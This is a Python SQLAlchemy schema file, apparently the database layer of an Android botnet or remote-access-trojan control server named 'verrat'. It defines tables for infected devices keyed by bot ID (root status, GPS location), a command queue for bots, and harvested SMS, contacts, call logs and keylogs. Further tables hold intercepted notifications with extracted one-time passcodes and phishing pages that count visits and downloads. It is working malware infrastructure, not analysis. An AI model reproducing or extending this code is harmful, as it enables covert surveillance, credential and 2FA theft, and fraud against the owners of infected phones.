from datetime import datetime
from sqlalchemy import (
    create_engine, Column, String, Integer, Boolean,
    Float, Text, DateTime
)
from sqlalchemy.orm import declarative_base, sessionmaker

DATABASE_URL = "sqlite:////app/data/verrat.db"
# FIX: added check_same_thread=False for SQLite to work with async FastAPI
engine = create_engine(
    DATABASE_URL,
    connect_args={"check_same_thread": False}
)
SessionLocal = sessionmaker(autocommit=False, autoflush=False, bind=engine)
Base = declarative_base()


def get_db():
    db = SessionLocal()
    try:
        yield db
    finally:
        db.close()


class Device(Base):
    __tablename__ = "devices"
    bot_id       = Column(String, primary_key=True, index=True)
    model        = Column(String,  default="")
    manufacturer = Column(String,  default="")  # FIX: was missing, caused AttributeError
    version      = Column(String,  default="")
    android_id   = Column(String,  default="")
    ip           = Column(String,  default="")
    battery      = Column(Integer, default=0)
    is_rooted    = Column(Boolean, default=False)
    is_online    = Column(Boolean, default=False)
    lat          = Column(Float,   nullable=True)
    lng          = Column(Float,   nullable=True)
    first_seen   = Column(DateTime, default=datetime.utcnow)
    last_seen    = Column(DateTime, default=datetime.utcnow)


class CommandQueue(Base):
    __tablename__ = "commands"
    id         = Column(Integer, primary_key=True, autoincrement=True)
    bot_id     = Column(String,  index=True)
    cmd_type   = Column(String)
    payload    = Column(Text,    default="{}")
    status     = Column(String,  default="pending")  # pending | sent | acked
    created_at = Column(DateTime, default=datetime.utcnow)
    acked_at   = Column(DateTime, nullable=True)


class SmsRecord(Base):
    __tablename__ = "sms"
    id      = Column(Integer, primary_key=True, autoincrement=True)
    bot_id  = Column(String, index=True)
    address = Column(String)
    body    = Column(Text)
    date    = Column(String)
    type    = Column(String, default="inbox")


class ContactRecord(Base):
    __tablename__ = "contacts"
    id     = Column(Integer, primary_key=True, autoincrement=True)
    bot_id = Column(String, index=True)
    name   = Column(String)
    phone  = Column(String)


class CallRecord(Base):
    __tablename__ = "calls"
    id       = Column(Integer, primary_key=True, autoincrement=True)
    bot_id   = Column(String, index=True)
    number   = Column(String)
    name     = Column(String, default="")
    duration = Column(Integer, default=0)
    type     = Column(String, default="incoming")
    date     = Column(String)


class KeylogRecord(Base):
    __tablename__ = "keylogs"
    id        = Column(Integer,  primary_key=True, autoincrement=True)
    bot_id    = Column(String,   index=True)
    app_name  = Column(String,   default="")
    text      = Column(Text)
    timestamp = Column(DateTime, default=datetime.utcnow)


class NotifRecord(Base):
    __tablename__ = "notifications"
    id        = Column(Integer,  primary_key=True, autoincrement=True)
    bot_id    = Column(String,   index=True)
    app       = Column(String,   default="")
    title     = Column(String,   default="")
    body      = Column(Text,     default="")
    is_otp    = Column(Boolean,  default=False)
    otp_code  = Column(String,   nullable=True)
    timestamp = Column(DateTime, default=datetime.utcnow)


class PhishingPage(Base):
    __tablename__ = "phishing"
    id        = Column(Integer, primary_key=True, autoincrement=True)
    slug      = Column(String,  unique=True, index=True)
    template  = Column(String)
    title     = Column(String,  default="")
    visits    = Column(Integer, default=0)
    downloads = Column(Integer, default=0)


class AuditLog(Base):
    __tablename__ = "audit"
    id        = Column(Integer,  primary_key=True, autoincrement=True)
    user      = Column(String)
    action    = Column(String)
    detail    = Column(Text,     default="")
    timestamp = Column(DateTime, default=datetime.utcnow)


def init_db():
    Base.metadata.create_all(bind=engine)
